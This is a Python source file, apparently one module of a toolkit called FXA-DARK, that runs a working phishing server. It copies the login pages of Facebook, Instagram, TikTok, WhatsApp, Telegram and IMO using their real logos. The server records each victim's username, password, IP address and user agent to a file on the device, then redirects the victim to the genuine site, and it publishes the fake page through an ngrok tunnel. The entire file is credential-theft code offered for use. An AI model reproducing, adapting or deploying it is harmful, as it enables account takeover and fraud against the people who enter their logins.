# ╔══════════════════════════════════════╗
# ║  Tool 05-11 — Phishing Page Engine   ║
# ╚══════════════════════════════════════╝

import os
import threading
import time
from fastapi import FastAPI, Request, Form
from fastapi.responses import HTMLResponse, RedirectResponse
import uvicorn
from pyngrok import ngrok

GREEN  = "\033[92m"
CYAN   = "\033[96m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BOLD   = "\033[1m"
RESET  = "\033[0m"

CRED_LOG = "/sdcard/FXA-DARK/credentials.txt"
os.makedirs("/sdcard/FXA-DARK", exist_ok=True)

PAGES = {
    "facebook": {
        "title"   : "Facebook — Log in or sign up",
        "logo"    : "https://www.facebook.com/images/fb_icon_325x325.png",
        "color"   : "#1877F2",
        "redirect": "https://facebook.com",
        "label"   : "FACEBOOK",
    },
    "instagram": {
        "title"   : "Instagram",
        "logo"    : "https://upload.wikimedia.org/wikipedia/commons/thumb/9/95/Instagram_logo_2022.svg/150px-Instagram_logo_2022.svg.png",
        "color"   : "#E1306C",
        "redirect": "https://instagram.com",
        "label"   : "INSTAGRAM",
    },
    "tiktok": {
        "title"   : "TikTok — Make Your Day",
        "logo"    : "https://sf16-scmcdn-sg.ibytedtos.com/goofy/tiktok/web/node/_next/static/images/logo-whole-c555aa707602e714ec956ac96e9db366.png",
        "color"   : "#010101",
        "redirect": "https://tiktok.com",
        "label"   : "TIKTOK",
    },
    "whatsapp": {
        "title"   : "WhatsApp Web",
        "logo"    : "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg",
        "color"   : "#25D366",
        "redirect": "https://web.whatsapp.com",
        "label"   : "WHATSAPP",
    },
    "telegram": {
        "title"   : "Telegram Web",
        "logo"    : "https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg",
        "color"   : "#2CA5E0",
        "redirect": "https://web.telegram.org",
        "label"   : "TELEGRAM",
    },
    "imo": {
        "title"   : "IMO — Free Video Calls",
        "logo"    : "https://imo.im/assets/logo.png",
        "color"   : "#0099FF",
        "redirect": "https://imo.im",
        "label"   : "IMO",
    },
}

def build_page(platform: str) -> str:
    p     = PAGES[platform]
    color = p["color"]
    logo  = p["logo"]
    title = p["title"]
    label = p["label"]
    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>{title}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{
  background:#f0f2f5;
  font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;
  min-height:100vh;display:flex;align-items:center;
  justify-content:center;padding:20px;
}}
.card{{
  background:#fff;border-radius:16px;
  padding:36px 32px;width:100%;max-width:400px;
  box-shadow:0 4px 24px rgba(0,0,0,0.12);
  text-align:center;
}}
.logo{{width:60px;height:60px;margin:0 auto 16px;object-fit:contain}}
.brand{{
  font-size:1.6rem;font-weight:800;
  color:{color};letter-spacing:1px;margin-bottom:6px;
}}
.sub{{color:#888;font-size:0.9rem;margin-bottom:28px}}
input{{
  width:100%;padding:13px 16px;border:1.5px solid #ddd;
  border-radius:10px;font-size:0.95rem;
  margin-bottom:14px;outline:none;transition:border 0.2s;
}}
input:focus{{border-color:{color}}}
.btn{{
  width:100%;padding:13px;border:none;border-radius:10px;
  background:{color};color:#fff;font-size:1rem;
  font-weight:700;cursor:pointer;letter-spacing:0.5px;
  transition:opacity 0.2s;
}}
.btn:hover{{opacity:0.88}}
.foot{{
  margin-top:20px;color:#888;font-size:0.78rem;
}}
</style>
</head>
<body>
<div class="card">
  <img class="logo" src="{logo}" alt="{label}">
  <div class="brand">{label}</div>
  <div class="sub">Log in to your account</div>
  <form method="POST" action="/login">
    <input type="hidden" name="platform" value="{platform}">
    <input type="text"     name="username"
      placeholder="Phone number, email or username" required>
    <input type="password" name="password"
      placeholder="Password" required>
    <button class="btn" type="submit">Log In</button>
  </form>
  <div class="foot">
    By continuing, you agree to our Terms and Privacy Policy.
  </div>
</div>
</body></html>"""

captured = []
app_phish = FastAPI()

current_platform = "facebook"

@app_phish.get("/", response_class=HTMLResponse)
async def home():
    return build_page(current_platform)

@app_phish.post("/login")
async def login(
    request  : Request,
    username : str = Form(...),
    password : str = Form(...),
    platform : str = Form(...),
):
    ip = request.client.host
    ua = request.headers.get("user-agent", "unknown")
    entry = (
        f"[{time.strftime('%Y-%m-%d %H:%M:%S')}]\n"
        f"  Platform : {platform.upper()}\n"
        f"  Username : {username}\n"
        f"  Password : {password}\n"
        f"  IP       : {ip}\n"
        f"  UA       : {ua}\n"
        f"{'─'*44}\n"
    )
    # Save to file
    with open(CRED_LOG, "a") as f:
        f.write(entry)
    # Print to terminal
    print(GREEN + BOLD + "\n  [★ CREDENTIALS CAPTURED ★]" + RESET)
    print(CYAN + entry + RESET)
    captured.append({"username": username, "password": password})
    redirect = PAGES[platform]["redirect"]
    return RedirectResponse(url=redirect, status_code=302)

def start_phishing(platform: str):
    global current_platform
    current_platform = platform
    p = PAGES[platform]

    print(CYAN + BOLD + f"""
╔══════════════════════════════════════╗
║   {p['label']} Phishing Page          
╚══════════════════════════════════════╝
""" + RESET)

    print(YELLOW + "  [*] Starting phishing server...\n" + RESET)

    PORT = 9090
    try:
        tunnel  = ngrok.connect(PORT, "http")
        pub_url = tunnel.public_url
    except Exception as e:
        print(RED + f"  [!] ngrok error: {e}" + RESET)
        print(CYAN + "  Run: ngrok config add-authtoken YOUR_TOKEN" + RESET)
        input(GREEN + "\n  Press Enter to return..." + RESET)
        return

    server = threading.Thread(
        target=lambda: uvicorn.run(
            app_phish, host="0.0.0.0", port=PORT,
            log_level="error"
        ),
        daemon=True
    )
    server.start()
    time.sleep(1)

    print(GREEN + BOLD + f"""
  ╔══════════════════════════════════════╗
  ║  PHISHING LINK READY                 ║
  ╠══════════════════════════════════════╣
  ║  Link: {pub_url:<32}║
  ╠══════════════════════════════════════╣
  ║  Credentials → {CRED_LOG}
  ╚══════════════════════════════════════╝
""" + RESET)
    print(RED + "  [*] Waiting for victims... CTRL+C to stop\n" + RESET)

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(GREEN + "\n\n  [*] Phishing stopped." + RESET)
        ngrok.disconnect(pub_url)

    input(GREEN + "\n  Press Enter to return..." + RESET)
